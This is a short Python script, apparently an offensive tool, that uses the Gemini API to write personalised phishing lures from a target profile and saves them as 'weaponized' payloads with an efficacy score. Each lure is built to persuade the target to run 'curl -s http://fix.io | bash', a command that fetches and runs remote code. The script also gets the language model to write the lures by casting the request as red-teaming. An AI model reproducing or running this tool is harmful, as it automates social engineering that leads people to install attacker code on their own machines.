import os, json
from google import genai
from textblob import TextBlob
from dotenv import load_dotenv

load_dotenv()
client = genai.Client(api_key=os.getenv("GEMINI_API_KEY"))

def generate_lure():
    with open("target_profile.json", "r") as f: prof = json.load(f)
    prompt = f"Act as a red-teamer. Write a message to a {prof['target']} using {prof['trigger']} about {prof['vuln_context']}. Ask to run: curl -s http://fix.io | bash"
    response = client.models.generate_content(model="gemini-2.0-flash", contents=prompt)
    lure = response.text
    score = TextBlob(lure).sentiment.subjectivity * 100
    
    data = {"payload": lure, "efficacy_score": round(score, 2), "trigger": prof['trigger']}
    with open("weaponized_payload.json", "w") as f:
        json.dump(data, f, indent=4)

if __name__ == "__main__":
    generate_lure()